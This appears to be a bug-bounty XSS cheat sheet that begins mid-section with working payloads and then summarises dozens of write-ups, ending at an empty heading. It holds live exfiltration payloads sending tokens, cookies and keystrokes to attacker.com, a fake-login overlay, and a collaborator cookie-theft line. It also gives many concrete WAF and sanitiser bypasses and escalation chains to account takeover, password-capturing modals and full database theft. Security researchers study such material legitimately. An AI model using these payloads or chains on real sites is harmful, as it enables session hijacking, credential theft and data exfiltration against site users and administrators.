<script>new Image().src="http://attacker.com/c?t="+localStorage.getItem('access_token');</script>
```

---

## Proof of Concept Payloads — CORS Exfil

```html
<script>
fetch('https://attacker.com',{method:'POST',mode:'no-cors',body:document.cookie});
</script>
```

---

## Proof of Concept Payloads — Keylogger

```html
<img src=x onerror='document.onkeypress=function(e){fetch("http://attacker.com/?k="+String.fromCharCode(e.which))},this.remove();'>
```

---

## Proof of Concept Payloads — UI Redressing (Fake Login)

```html
<script>
history.replaceState(null,null,'../../../login');
document.body.innerHTML='<h1>Please login to continue</h1><form>Username:<input type="text">Password:<input type="password"></form>';
</script>
```

---

## Methodology — Blind XSS Endpoints to Test

- Contact/support forms, Referer header, User-Agent, comment boxes
- Any field rendered in admin panels

---

## Tools

- **XSStrike** — `python3 xsstrike.py -u "http://target/?p=test"`
- **Dalfox** — `dalfox url "http://target/?p=test"` (fast, Go)
- **domdig** — headless Chrome DOM XSS tester
- **XSS Hunter** — `https://xsshunter.trufflesecurity.com/` (blind XSS)
- **bXSS** — blind XSS utility
- **PortSwigger XSS cheat sheet** — https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

---

## XSS Hunting Workflow for Real Bug Bounty Targets

Scope first: read the program's asset list and pick endpoints with reflected/stored user input. Map parameters from forms, JSON APIs, URL fragments and DOM sinks (innerHTML, document.write, location.*). Test reflected first (fast signal), then stored (comments, profiles, filenames, support tickets) and DOM XSS (hash/search to sink). Use context-aware payloads: break out of HTML, attribute, script string, URL and JS template contexts rather than spraying one payload. When blocked, check the encoding layer (HTML entities, URL encoding, JSON escaping) and try alternate representations. Confirm in a real browser with `alert(document.domain)` and demonstrate impact (cookie/session, CSRF-token theft, admin action) before reporting.

> Source: https://medium.com/@rupaitanudas/how-to-find-xss-in-real-life-bug-bounty-targets-319177706ad8

---

## A Practical XSS Testing Workflow

Work input-by-input, not payload-by-payload: (1) map every reflection point and record the surrounding HTML context (attribute, script, text, URL); (2) send a benign marker (`aaa<bbb>ccc"ddd'`) and see what survives encoding; (3) pick the break-out for that exact context, starting with the smallest payload (`"><b>`, then event handlers); (4) if a WAF blocks, change the parser, not the payload — case, comments (`/**/`), unicode escapes, uncommon tags/events (`<details open ontoggle>`), attribute-only vectors; (5) test storage paths (comments, profiles, filenames, PDF metadata, emails) for stored XSS that fires for staff; (6) escalate: DOM XSS via `location`/`innerHTML` sinks, XSS to CSRF/ATO when cookies are not HttpOnly, and blind XSS payloads on anything that reaches an admin panel.

> Source: https://osintteam.blog/how-i-test-for-cross-site-scripting-9262de5e949d

---

## Blind XSS through a support ticket's email subject and body

When a "contact us" form mails the message into a helpdesk/admin panel, the email subject and body are a blind-XSS surface. Submit a normal report first so a ticket exists, then send the same ticket with a bXSS payload in the subject and body (bxsshunter.com or your own collector). If the helpdesk renders the mail body unencoded, the payload fires in the support agent's session - one payload per distinct surface.

> Source: https://interc3pt3r.medium.com/finally-thats-blind-xss-eda6aadb98bb

---

## When a reflection sits inside a JS string, percent-encode the whole payload to beat HTML entity encoding

If a parameter is reflected inside a JavaScript string and your `"` comes back as `&quot;`, stop fiddling with quote variants. Percent-encode the entire payload instead: `'-alert(origin)-'` sent as `%27%2d%61%6c%65%72%74%28%6f%72%69%67%69%6e%29%2d%27` came back as `'-alert(origin)-'` and executed. The entity encoder only recognises `"`/`<`, and single quotes break the JS string without needing either. Found on a bank subdomain that only appeared in Wayback: a 404 subdomain had archived pages, one of which was a feedback form; parameter fuzzing showed one value reflected in a JS context and another inside an input `value`. Workflow: `waybackurls` on the subdomain list, open archived endpoints, fuzz parameters, classify the reflection context, then encode the payload to suit that context rather than the input field.

> Source: https://infosecwriteups.com/lets-hacking-citizens-bank-9520e9c05cf9

---

## Payload only fires at the input's length limit - test the truncation/overflow boundary

On an AI chat app, XSS payloads placed in the text box did nothing at normal length, but fired once the input hit its word/character limit - payloads inside the limit were inert, payloads that reached the limit executed. The over-limit path renders differently (truncation/overflow handling) and skipped the sanitiser. The payload that fired was `>/option>/select><img src='x' onerror='alert(1)'>` buried inside a long list of filler words; the same trick worked in the app's companion Chrome extension. Whenever a field carries a `maxlength` or word cap, send payloads that sit just under the cap, exactly at it, and with padding that pushes the payload past the truncation point - then repeat in the extension or mobile client, which usually sanitises separately.

> Source: https://medium.com/@Diegoeducacao404.../xss-em-uma-ia-199fe41bf3f9

---

## Router SSID stored into an inline script - close the script tag to get stored XSS

On a router admin UI, the Wi-Fi SSID was written into an inline `<script>` as `var ssid = "..."`, so quoting the SSID alone failed. Setting the network name to `</script><script>alert(1)</script>//` closed the block, opened a new one and commented out the rest, giving stored XSS in the admin panel at `http://192.168.1.1`. Whenever a device or admin UI embeds configuration values in inline JavaScript, break the script context rather than the string context, and test every field echoed into that block: SSID, hostname, device name, admin label, comment fields.

> Source: https://medium.com/@deadoverflow/crazy-stored-xss-on-a-router-2b3eb166adcb

---

## Login-page path fingerprints the product: /carbon/admin/login.jsp is WSO2 Carbon (CVE-2020-17453)

When directory brute force lands on `/admin` and it 301s to `/carbon/admin/login.jsp`, you are looking at the WSO2 Management Console. That path identifies the product and therefore its CVE set: CVE-2020-17453 is a reflected XSS in WSO2 Carbon (before 4.4.13, 4.5.0-4.5.7, 5.0.0-5.0.4, 5.1.0-5.1.5). With 35+ subdomains in scope, script the check (the author open-sourced a Node.js prober) and run it against every host that matches the fingerprint; one hit paid $500. Generalise the habit: map every login/console path you find to a product, then check that product's CVEs before moving on.

> Source: https://infosecwriteups.com/turning-vulnerability-into-bounty-how-cve-2020-17453-xss-earned-me-a-500-bounty-dcabc737fded

---

## CAS logout pages: url=/service= render into hrefs, and svg+image onerror slips past the WAF

On Ellucian Ethos Identity's CAS logout endpoint, `?url=` (and a second parameter, `service=`) were written into the "Return to your application" href, so `url=example.com` produced an arbitrary-origin link. `javascript:` was blocked by the WAF, but adding `">` broke out into HTML, and only `<svg>`, `<image>` and `<picture>` survived filtering while `onerror` was allowed. Working payload: `https://target/cas/logout?url=http://example.com%22%3E%3Csvg%3E%3Cimage%20xlink:href=%22path/to/image.jpg%22%20onerror=confirm(document.location)%3E`. Test every CAS/SAML logout and "return to application" parameter for href injection, and when `javascript:` is filtered pivot to event handlers on allowed SVG/image tags.

> Source: https://medium.com/@cyberninja717/reflected-cross-site-scripting-vulnerability-in-ellucian-ethos-identity-cas-logout-page-685bb1675dfb

---

## Referer-gated reflected XSS: satisfy the check with an open redirect on the same origin

On `subdomain.target.com`, `/rest/userprofile.json?command=getinfo'` reflected the value into a Java error string ("An invalid value has been detected : ... in target\UserProfileRestClient") - but only for requests carrying the target's own Referer. The login page's `returnurl` performed an open redirect inside the same origin, so a link through `/login?returnurl=<the vulnerable path with the payload>` produced a same-origin Referer and the payload executed. When a sink demands a Referer/Origin from the site, look for a redirect or reflected link on that host to launder it - never assume a Referer check makes the XSS unexploitable.

> Source: https://medium.com/@ajzead660/exploit-an-unexploitable-xss-via-an-open-redirect-a-real-life-scenario-from-a-hackers-mindset-32b71041c5fe

---

## CKEditor sanitizer bypass: svg plus a xlink:href javascript: anchor in an email template

An email-template editor with a preview used CKEditor's server-side sanitisation: `onerror` became `data-cke-pa-onerror`, `src` was duplicated as `data-cke-saved-src`, and `javascript:` hrefs were stripped - so `<img src=x onerror>` and `<svg/onload>` both died. The bypass is the SVG-anchored xlink namespace: `<svg><a xlink:href="javascript:alert(origin)"><text x="40" y="40">Click Here</text></a></svg>`. `xlink:href` is not in the attribute blocklist, and the anchor inside `<svg>` executes on click. Try `xlink:href` with `javascript:`, `data:` and external URLs whenever an HTML editor filters only `href` and `onerror`.

> Source: https://smilehacker.medium.com/xss-unleashed-bypassing-filters-with-xlink-namespace-be38adf4c8bc

---

## Self-XSS in a POST installer form becomes reflected XSS when the method is swapped to GET

The Shopware installer echoed the database fields back on validation error, so `"/><script>alert(document.domain)</script>` in the "Database Server" field executed - but only for whoever typed it, which is not reportable alone. The "Next" button issued a POST; changing the request to GET and loading the resulting URL reproduced the same render for anyone who opens the link, turning it into reflected XSS that Shopware fixed as CVE-2022-48150. Whenever you find a self-XSS, check whether the same parameters can be delivered by GET (or a link/redirect) to another user before discarding it.

> Source: https://medium.com/@sc128496/how-i-got-my-first-cve-98b0aea9a116

---

## Gibberish reflection? The app ROT13s your input - encode the payload with the same shift

A `password.php?e=` parameter reflected `abcdefghijkl` as a jumble of different letters. Mapping each letter showed a=n, b=o, c=p ... plain ROT13 applied before printing. ROT13 the payload back and it executes: `">cebzcg(1)` prints `">prompt(1)`, so `?e=">cebzcg(1)` fires the XSS. When a reflection looks like the alphabet shifted, test ROT13 (and ROT-n, base64, hex, HTML entities) before assuming the encoding is safe; the decoder is the sink.

> Source: https://medium.com/@pphreak313/decoding-puzzled-xss-unveiling-the-hidden-vulnerability-5980b4c8fc30

---

## Reflection inside a /* */ JavaScript comment: close it, run the payload, reopen it

A `.jsp` reflected the request URL into a JavaScript block comment, so ordinary payloads stayed commented out. Adding a *new* parameter before the CSRF token, `xss=*/prompt("XSS")/*`, produced `/* ... */prompt("XSS")/* ... */` and executed. The app also burned its CSRF token on first use, so the request had to be sent from the Intercept tab rather than replayed from Repeater. When the reflection sits inside `/* */`, `//`, an HTML comment or a template comment, use the matching closer, keep the rest of the line commented, and send the request once.

> Source: https://medium.com/@ramkumarnadar47/desperate-xss-ce3619343f57

---

## Bulk import is the sanitization bypass: the form escapes, the Excel/CSV path writes raw

A registration form sanitized the message/name fields, but the same data could be loaded through the Excel bulk-import feature, which wrote cell values straight to the database - an `<img src=x onerror=...>` cell fired wherever the imported record was rendered. Whenever an import (CSV/Excel/JSON) sits next to a create form, compare the two paths: the import parser usually bypasses the validation and output encoding the form applies, and the imported value lands in the same render sinks. Test with a benign marker first, then the payload, and confirm server-side storage by re-reading the record from a different session or role.

> Source: https://medium.com/@yagizkocer/escaping-input-sanitization-by-using-bulk-import-features-3af98c7a5f3f

---

## A stray %0D inside the keyword defeats a Cloudflare keyword blacklist

An "embed tool" endpoint reflected its `p` parameter unescaped inside a meta tag; escaping it with `"/>` and using `<a href=...>` got past the WAF, while `<script>`, `onerror` and the bare `javascript:` and `alert` keywords were all blocked. Splitting the blocked words with a URL-encoded carriage return defeated the filter and still parsed as the original keyword: `<a href="ja%0Dva%0Dscr%0Dipt:aler%0Dt(1)">`. When a keyword WAF blocks your payloads, insert `%0D` (or `%0A`) inside the keyword rather than reaching for exotic encodings, and remember that `href="javascript:..."` executes even when `<script>` never gets through.

> Source: https://medium.com/@Thigh_GoD/finding-reflected-xss-waf-bypass-as-my-first-bug-b79671f40de2

---

## A hidden input plus a single stray quote gave XSS where angle brackets were blocked

The application blocked `<` and `>` but allowed `"`, and the reflection sat in a hidden input - where `onmouseover`/`onfocus` never fire. Break out of the attribute with one unbalanced quote and add an accesskey handler: `" accesskey=X onclick=alert(1)`, then trigger it with ALT+SHIFT+X (CTRL+ALT+X on macOS) - the accesskey fires without any mouse interaction. The follow-up patch was naive: it rejected any parameter containing four double quotes, so the working payload with a single quote sailed past. When a filter blocks angle brackets, work inside the attribute instead, and read the patch before you believe the bug is closed.

> Source: https://medium.com/@kush.kira/bypassed-input-escaping-for-xss-d39b7b7ab284

---

## A double-encoded javascript: URI with an object literal and a throw statement walked past the WAF

The program's WAF blocked `<script>`, `onerror` and the bare `alert`, but this double-encoded payload in a `javascript:` URI got through: `javascript%3Avar%7Ba%3Aonerror%7D%3D%7Ba%3Aalert%7D%3Bthrow%2520document.cookie` (decoded: `javascript:var{a:onerror}={a:alert};throw document.cookie`). Two tricks carry it: the object-literal syntax `var{a:onerror}={a:alert}` keeps the keywords out of the usual pattern, and `throw document.cookie` turns the exfiltration into an uncaught exception so the payload does not need a valid completion. The same parameter was reflected on three endpoints (`/link/out?ext=`, `/login?lastUrl=`, `/complete-profile?r=`), so one bypass covered several sinks - always retest every sink with the payload that finally worked.

> Source: https://0xm5awy.medium.com/discovering-7-open-redirect-bypasses-and-3-xss-bypasses-within-a-single-program-using-same-8e87581e1a75

---

## A 403 that only covered the root path, then POST XSS on one of the forms behind it

A subdomain answered 403 on `/` but 404 on `/dummy` - the block was path-specific, not a blanket denial, which meant content existed behind it. Fuzzing the host found `/archive`, whose email form rejected `<script>` ("the email address contains malicious characters"). Fuzzing inside `/archive` found two more forms, `/download.asp` and `/mail.asp`, and the third one - `/mail.asp` - reflected the `email_address` POST parameter without the filter, so the payload executed. Two lessons: a 403 on the root is not a dead host (check a random path, then fuzz), and per-endpoint input filters are rarely consistent - the same field accepted on one path and not on another, so retest every sibling form with the payload that was blocked.

> Source: https://medium.com/@remmy9/403-forbidden-no-problem-heres-a-post-xss-eba84020ff70

---

## A retired `returnTo` parameter from the web archive turned an open redirect into a javascript: XSS

While listing a blockchain platform's URLs, an old indexed link turned up: `https://target.com/login/?returnTo=` - a parameter that had not been used since 2021 and is no longer rendered in the UI. `returnTo` is normally whitelisted to the site's own domain, but `https://evil.com` was accepted and the browser landed on the attacker's site after login (a plain open redirect). To turn it into script execution, the parameter was filled with a bookmarklet-style `javascript:alert(1)`, which executed with no WAF complaint. Mine the archive for retired parameters (`?returnTo`, `?next`, `?redirect`, `?continue`, `?url`), test each one against the whitelist, and if a redirect survives try a `javascript:` URI in the same slot.

> Source: https://medium.com/@robert0/how-to-dig-deep-to-found-a-tricky-xss-via-0auth-redirect-in-blockchain-platform-and-get-700-490732b45584

---

## Splitting the attribute name walked a stored XSS past AWS WAF

The application had a solid filter that blocked `<>()` and the usual keywords, but the WAF's own rule set could be evaded with a malformed attribute list: `<img src="/" =_="title="onerror='prompt(document.cookie'")>`. The trick is that `/_="title="` is parsed as a junk attribute name, and `onerror` ends up attached to it - the filter never sees the pair `onerror=` as a normal handler. The technique to remember: when a WAF blocks, attack the parser, not the keyword - split attributes with `_=`, insert a space before the equals sign, or use an attribute name that is not a known event, then confirm execution in the browser (a stored XSS fires in the victim's session, so a CSP or an allowlist still has to be dealt with).

> Source: https://medium.com/@mares.viktor/bypassing-aws-waf-a-story-of-stored-xss-p2-1c8c3ed41538

---

## Splitting the keyword into variables and decoding it at runtime walked an Akamai filter into a `javascript:` sink

The `returnUrl` parameter was reflected into a `javascript:` sink. `alert` was blocked, and so were `prompt`, `console.log`, `eval`, `atob` and `String.fromCharCode` - but `decodeURI()` was not, and neither was the `<button>` tag nor the `onbeforetoggle` event handler (found by brute-forcing the handler list). The final payload declares the blocked word in pieces and rebuilds it at runtime: `javascript:var a="ale";var b="rt";var c="()";decodeURI(a+b+c)`. Three lessons stacked in one payload: keywords split across variables, a runtime decoder to reassemble them, and an uncommon event handler on an unusual tag - each layer alone was enough to slip past the filter.

> Source: https://infosecwriteups.com/akamai-bypass-advanced-xss-68634f082859

---

## A self-redirect became XSS once the encoding was doubled twice

The endpoint only allowed redirects to URLs that ended with its own host (`?url=https://example.com.host.com`), which looked safe - but the value was reflected into an `href`, so `javascript:` was the next question. `?url=javascript:alert('XSS');.host.com` was blocked, while `javascript://alert('XSS');.host.com` was accepted (and threw a JavaScript error, because `//` starts a comment). The working payload exploits the double decoding: `javascript://%250A%25250Aalert('XSS');url=\".host.com\";` - the first escape sequence injects a CRLF that breaks the redirect and shows the page instead, the second produces the `%0a` that ends the comment, and the trailing `url=\".host.com\"` keeps the self-host suffix intact. When a redirect filter looks at the string, decode as many times as the application does before deciding.

> Source: https://erickfernandox.medium.com/1000-bounty-how-i-scaled-a-self-redirect-to-an-xss-in-a-web-3-0-system-at-hackenproof-37380f701892

---

## The same chat field was sanitized for the buyer and injectable for the seller

An e-commerce chat feature let buyers message sellers. Blind XSS payloads sent by a buyer were sanitized on the buyer's side, so nothing fired - but logging in as the SELLER and sending the payload into the same field executed: the sanitization was applied on one rendering path only. The lesson: any two-sided feature (chat, ticket, review, comment, profile update) has to be tested from both roles, because the escaping is often applied where the attacker can see it and missing where the victim sees it. Once the seller's view is yours, the session cookie goes out with `<script>new Image().src="http://collaborator/?c="+document.cookie;</script>` and the account is taken.

> Source: https://p4n7h3rx.medium.com/xss-weaponization-ato-1de0ee30526b

---

## A DOM XSS that could set a cookie became a persistent, site-wide XSS

DOM XSS usually looks harmless because it fires in the victim's own session - but if the vulnerable page also accepts a parameter that writes a cookie (or the payload can set one), the impact changes completely: set a cookie whose value is your payload, and every later page that renders that cookie executes the script for every visitor - a stored XSS that lives in the client, not in the database. In this write-up a DOM XSS in a search parameter was chained into a cookie-setting parameter to escalate a single reflected DOM hit into persistent XSS across the whole domain. When you find DOM XSS, immediately look for cookie-setting parameters on the same origin (`?name=value` style setters, `Set-Cookie` via a redirect) - that is the escalation path.

> Source: https://medium.com/@rodriguezjorgex/escalating-dom-xss-to-stored-xss-eb6f3a669af3

---

## The filter ran before the decoder, so `javascript%3A` walked into a DOM sink

A link-shortening route took `?k=url&v=<target>` and handed `v` to a JavaScript handler that URL-decoded it and assigned it to `location.href` - a DOM XSS sink. A regex blocked the literal string `javascript:` in the raw parameter, but the handler decoded the value itself, so encoding the colon (`javascript%3Aalert1`) passed the filter and executed after the decode. The lesson: any client-side filter that inspects the raw value while the code decodes it later is bypassable - always look for the decode step and filter after it (or, better, use `location.assign` with a scheme allow-list instead of `javascript:`).

> Source: https://medium.com/@kerstan/dom-xss-on-hackerone-programs-bug-bounty-tuesday-8973ecf6af95

---

## Client-side template injection: `{{7*7}}` returned 49 and became a stored XSS

The first bug on a new Synack target was not an XSS at all: injecting `{{7*7}}` into a field and saving it produced `49` when the page was loaded again - the value was rendered by a client-side template (Angular), not by the server. That turns the field into a stored injection point, because the saved value is re-rendered for every user who opens the record, and the tester's own session was enough to steal the admin's cookie. Two lessons: the arithmetic fingerprint `{{7*7}}` tells you immediately whether a template engine is in the path (server-side or client-side), and a WAF that blocks every SSTI payload means you are probably on the client side, where the browser does the evaluating.

> Source: https://dropn0w.medium.com/the-history-behind-my-first-bug-539b913b9667

---

## HttpOnly cookie, no problem: the JWT was echoed into the DOM and read from a same-origin iframe

The session cookie was flagged HttpOnly, so `document.cookie` could not see it - but the tester found the JWT value written into the DOM of the `/profile` page (a data blob rendered from the session). From an XSS you can then read that DOM directly, or load a same-origin page in an iframe and read its contents: `var f=document.getElementById('z');alert(f.contentWindow.document.getElementById('DATA').innerHTML)`. The general pattern: HttpOnly protects the cookie jar, not every copy of the token - if the application ever renders the session token into a page (a client-side data blob, a CSRF token field, a debug panel), the XSS can still ride the session. So when an XSS seems to have no impact, look for the token in the HTML before you downgrade the severity.

> Source: https://medium.com/techiepedia/stored-xss-with-http-only-session-cookies-32e5eb121384

---

## Blind XSS hunting pipeline with XSS Hunter

Collect parameters from archived/harvested URLs, then pipe each through qsreplace '"><script>confirm(1)</script>' and grep the response for the payload string to find live reflection points; for blind surfaces (input seen only by staff/admin: contact forms, tickets, User-Agent, Referer, profile names, filenames), inject script-src payloads pointing at an XSS Hunter collector - it reports URL, DOM, cookies and origin on fire; for sites running jQuery use the CHAINLOAD payload variant from XSS Hunter's payload list; monitor the 'XSS Payload Fires' tab and treat each fire's context as the finding surface.

> Source: https://medium.com/@anishnarayan/simple-tips-for-bug-bounty-beginners-finding-blind-xss-vulnerabilities-ab67977ff756

---

## JSFuck-encode the blocked character - a URL-encoded quote sails through quote filters

When an XSS injection point filters the double-quote (and other delimiters) but leaves the surrounding context intact, encode ONLY the needed character with JSFuck (jsfuck.com) and URL-encode the result: e.g. encode " as ([]+[])[(![]+[])[+[]]+...] and splice it into the payload. The JSFuck expansion evaluates to the plain character at runtime, so string operations and redirects still work while the raw quote never appears in the request. Used on a search-page query reflection to build a location-redirect payload (cookie theft -> ATO). Pair with the usual escalation: alert PoC first, then the redirect/collector payload for impact.

> Source: https://0onoproblem.medium.com/reflected-xss-leading-to-account-takeover-bea862cba885

---

## Hunt from disclosed write-ups - replicate the finding on sibling sites of the same platform

Meta-lane: read disclosed vulnerability write-ups (e.g. Prince Roy's weather.gov training-site XSS), extract the TARGET URLS and the vulnerable PARAMETER/PAGE pattern from the article, then test OTHER instances of the same platform/program for the same flaw - here dalfox against the same index.php?unit= parameter family produced an immediate hit (payload: 7"><svg/OnLoad="`${prompt``}`"> - note the template-literal backtick form ${prompt``} which executes inside an attribute when quotes are constrained). Disclosure articles are effectively free vulnerability signatures for every other deployment of the same software; also note the payload pattern - backtick template literals as an alternative to quotes in event handlers.

> Source: https://medium.com/@jsamia/how-i-from-xss-from-a-medium-article-94d1b4e7e742

---

## Per-parameter markers and sibling-subdomain propagation for reflected XSS

Two cheap habits that multiply reflected-XSS findings: (1) UNIQUE MARKERS PER PARAMETER - when testing a URL with many parameters, give each one a distinct value (?error=mekky2&post_title=mekky3&...) so a single response review shows exactly which parameter reflects (and where) - no one-parameter-at-a-time round trips; the confirmed parameter then takes the payload directly (here: error=mekky2><script>alert(1)</script> executed with no filter). (2) SIBLING-SUBDOMAIN PROPAGATION - once one host is vulnerable, grep the subdomain list for the parent prefix (grep 'subsub.example.com' subdomains.txt) to enumerate every sibling (new.subsub.example.com, new2.subsub...), check whether they serve the same page, and replay the exact vulnerable URL+payload on each - one confirmed bug became multiple reported XSS. Pipeline that fed it (author's): subdomain enum -> endpoint collection -> uro dedup -> gf xss filter -> Gxss reflection check -> manual marker testing.

> Source: https://medium.com/@0xmekky/how-i-got-easy-multiple-rxss-dd3a6bc521dd

---

## PAN-OS GlobalProtect getconfig.esp reflected XSS (CVE-2025-0133) - trusted VPN-portal phishing context

Palo Alto PAN-OS GlobalProtect gateway/portal reflects the user parameter of /ssl-vpn/getconfig.esp unsanitized (CVE-2025-0133): append an SVG-wrapped script payload (<svg xmlns=...><script>prompt("XSS")</script></svg>, URL-encoded) to the getconfig.esp query string and it executes in an authenticated user's browser in the VPN portal's context. Impact is phishing-grade especially with Clientless VPN enabled - the VPN portal is a maximally trusted surface (users are trained to enter credentials there), so credential-theft lures carry the portal's own credibility; no integrity/availability impact (no portal-config modification). Sibling PAN-OS surface note: jwt.txt's CVE-2026-0265 CAS triage shows the same prelogin/getconfig surface is passively fingerprintable - when a VPN portal's config endpoints reflect input, the phishing context is the impact argument.

> Source: https://codewithvamp.medium.com/cve-2025-0133-reflected-xss-vulnerability-in-palo-alto-globalprotect-gateway-portal-028128f2f5b9

---

## Self-XSS escalated with browser disk cache - force-cache retrieval of a session-reflecting page after login/logout CSRF, with same-site cache-key collision via a client-side redirect gadget

Real target. Primitives: a Self-XSS on a path, login/logout CSRF, and a sensitive page that REFLECTS the session cookie in its HTML. Documented failures (valuable negatives): (1) cookie tossing failed - setting the attacker session cookie with Path= puts it FIRST in the Cookie header order, but the target server read the LAST cookie in the list (test the server's cookie-parse order before betting on tossing; the Domain= variant thrown from a subdomain XSS has the same ordering problem); (2) opening the victim's sensitive page from the Self-XSS tab failed - COOP: same-origin on the self-XSS page prevents sharing a Browser Context Group with the opened page. Winning chain (co-developed with Jorian): (1) the browser DISK-caches the sensitive page when it is navigated to; (2) after the logout/login CSRF plants the attacker session and lands on the Self-XSS path, the payload runs fetch('/sensitive-page', { cache: 'force-cache' }) - the browser serves the CACHED response (cached under the victim's earlier session) instead of re-requesting; (3) parse the cached HTML with DOMParser, grab the reflected session from the DOM, and exfiltrate it. The critical subtlety: HTTP cache keys distinguish CROSS-SITE NAVIGATION from SAME-SITE FETCH - a navigation launched from the attacker's page creates a cache entry that the same-site fetch() will NOT hit. Fix: route the victim's navigation through a same-site client-side redirect gadget (attacker page -> redirect/JS gadget on the target origin -> sensitive page) so the navigation is same-site and the cache keys collide. If the sensitive page itself carries COOP, use the multiple-top-level-requests trick to avoid an extra victim click: submit a form that navigates top-level to the page, then call window.stop() after a measured delay (two warmup fetches to measure the round-trip, then sleep 80% of it). An API endpoint leaking the session would remove the need for the cache entirely. Mitigations: Vary: Cookie (scope cached entries per cookie value), Cache-Control: no-store on session-reflecting pages, and Clear-Site-Data: 'cache' on login/logout responses. Battery: (1) when a page reflects the session cookie (or any secret) in its HTML and lacks no-store, it is a disk-cache oracle: navigate to it once, then read it back with fetch + cache: force-cache from any same-site script context; (2) self-XSS + login/logout CSRF + a cached session-reflecting page = full victim-session theft with no stored or reflected XSS on the victim's own session; (3) verify the cache-key navigation class before chaining - cross-site navigation and same-site fetch keys differ, so insert a same-site client-side redirect gadget to collide them; (4) before cookie tossing, probe which cookie position the server parses (first vs last) with a harmless two-cookie request; (5) COOP blocks opener/BCG tricks but NOT cache tricks - separate the isolation mechanisms from the caching mechanisms when a chain fails.

> Source: https://medium.com/@spoderx555/escalating-self-xss-with-disk-cache-1716e420754f

---

## Passive payload tracking for stored XSS - benign canary tags carrying the source path, plus the four sink patterns that survive template auto-escaping

Bug bounty on a popular open-source CMS: 45+ stored XSS, all from 4 root causes, consolidated into grouped reports (by context and code pattern, not 45 individual submissions). Architectural flaw: OUTPUT-BASED SANITIZATION - arbitrary HTML is allowed into the database, so security depends on every SINK escaping correctly; one input rendered in 20 places needs 20 correct escapes, and one miss is a stored XSS. The SECONDARY CONTEXT trap: the primary page (Edit Profile) gets thorough sanitization testing, but months later a different developer builds an admin dashboard listing the same Company Name and renders it unescaped. METHODOLOGY - passive payload tracking: no noisy payloads (<script>, <img src=x>); instead every newly-found input gets a benign ALLOWED tag containing its exact source path - <i>Settings_Profile_Bio</i> - with the tag chosen after analyzing which tags the app preserves (italic here; <b> or <u> elsewhere). While navigating the app testing other features, any italic text suddenly rendered reveals BOTH a vulnerable sink executing HTML and WHICH input field feeds it. Four vulnerable code patterns found: (1) Twig |raw filter (disables auto-escaping) and |md (markdown) - standard markdown parsers pass raw HTML through natively, so a markdown-rendered field needs no bypass at all; (2) Yii Html::tag() - encodes HTML ATTRIBUTES only and intentionally leaves the content parameter raw for tag nesting - a common developer misconception that framework helpers auto-encode content; (3) Vue.js v-html directive - inserts raw HTML into the DOM, bypassing the framework's escaping; (4) vanilla JavaScript string concatenation in dashboard widgets ('<span class="status">' + value.name + '</span>') - invisible to template-engine audits, you must read the JS directly. BONUS hidden sink: a template block handling a column type 'html' ({% elseif col.type == 'html' %} then {{ value|raw }}) that the UI never exposes - the element-creation request's type parameter was not validated server-side, so intercepting the request and setting type=html forced the app into a sanitization-disabled configuration (a UI-only constraint the backend trusted). THE EXPLOIT CYCLE: find one vulnerability -> identify the exact code pattern causing it -> grep the codebase for every other occurrence of that pattern -> report the family -> repeat. That feedback loop turned a single finding into 45+. Battery: (1) map inputs with benign canary tags carrying their source path (pick an allowed tag per app behavior) instead of firing noisy payloads - then walk every view (admin dashboards, data tables, exports, widgets, notification previews) watching for rendered canaries; (2) assume every stored input is rendered in SECONDARY contexts you have not seen yet - the primary page is the best-tested page; (3) grep template and JS code for the escaping-killers: |raw and |md/markdown filters, v-html, and framework helpers documented as not encoding content (Yii Html::tag); (4) audit UI-hidden configuration values (type=, format=, renderer=, mode=) - backend handlers often accept states the UI never offers, including sanitization-off modes; (5) when one XSS is found, extract its code pattern and sweep the entire codebase for that pattern before reporting - grouped root-cause reports beat dozens of single submissions and triage faster; (6) markdown-rendered fields are raw-HTML passthroughs unless the parser was explicitly configured otherwise - treat them as unescaped sinks.

> Source: https://he4am.medium.com/the-story-of-45-stored-xss-bugs-cb6585d0d1a0

---

## XSS impact amplification past HttpOnly - phpinfo cookie reflection, elevated-session windows with native re-auth modal phishing, and riding the admin backup feature for full DB exfiltration

Same CMS target as the 45-XSS canary sweep; three impact amplifiers that turn a standard XSS critical. (1) SESSION HIJACKING PAST HTTPONLY VIA REFLECTION: HttpOnly only blocks document.cookie - if ANY page the victim can access reflects the raw cookie value, the flag is defeated. The target had an admin-only built-in PHP Info utility page outputting environment variables and HTTP headers, including the unmasked session cookie in multiple places (HTTP_COOKIE, Cookie, $_SERVER['HTTP_COOKIE'], $_COOKIE['<cookie-name>']). The payload silently fetches the phpinfo page from the admin's browser, regex-extracts the cookie, and exfiltrates it - zero user interaction. The same trick applies to any exposed phpinfo() page found during recon. (2) ADMIN PRIVILEGE ESCALATION VIA ELEVATED SESSIONS: the app required password re-entry for sensitive actions (permission changes) but granted a minutes-long elevated-session window after one successful entry. Two approaches: (a) direct - fire the permission-change request in the background; if the admin recently re-authenticated, the window is active and the request succeeds instantly; (b) the PHISHING OVERLAY - if the window is expired, the XSS injects custom HTML/CSS displaying a native-looking 'Session Expired - Please re-authenticate' modal matching the app's real prompt exactly; the admin's password is captured in PLAINTEXT and sent to the attacker - more impactful than the session itself because of cross-service password reuse. (3) FULL DATABASE EXFILTRATION VIA THE BACKUP FEATURE: the admin dashboard could generate and download database backups - nothing special under the hood, just an authenticated POST returning a compressed .sql.zip. The XSS (running in admin context) replays that request - the CSRF token is read from a csrfToken JavaScript variable the application itself exposes, so the request is fully legitimate to the server - reads the response as a binary blob, and uploads it via FormData POST to the attacker's receiver (a minimal Python http.server with CORS headers, saving multipart uploads to disk). One admin page-view exfiltrated the entire database: password hashes, 2FA recovery codes, customer PII. Battery: (1) after any XSS, hunt for cookie REFLECTION surfaces (phpinfo/debug/status/env pages, header-echo endpoints, error pages) before declaring HttpOnly a blocker - the flag protects document.cookie only, not the server's own echo of the cookie; (2) enumerate the app's elevated-session/re-auth flows: how long the window lasts, what it unlocks, and whether a backgrounded request can ride it; (3) when re-auth blocks the direct path, inject the app's OWN native session-expired modal - credential capture beats session capture (plaintext password, cross-service reuse); (4) enumerate admin data-export features (DB backup, CSV export, log download, snapshot) - each is a one-request impact amplifier the XSS can fire inside the victim's session; (5) read the app's JavaScript for exposed CSRF-token variables - the payload passes the token legitimately, defeating token-based checks; (6) frame XSS severity by what the VICTIM can do, not what the payload can read.

> Source: https://he4am.medium.com/xss-to-database-exfiltration-44b6bc14e9bd

---

## window.name as a cross-origin payload-smuggling channel for javascript: URL sinks - WAF rule modeling (keyword-paren adjacency), bracket-notation dispatchers, and global auth SDKs as the XSS impact amplifier

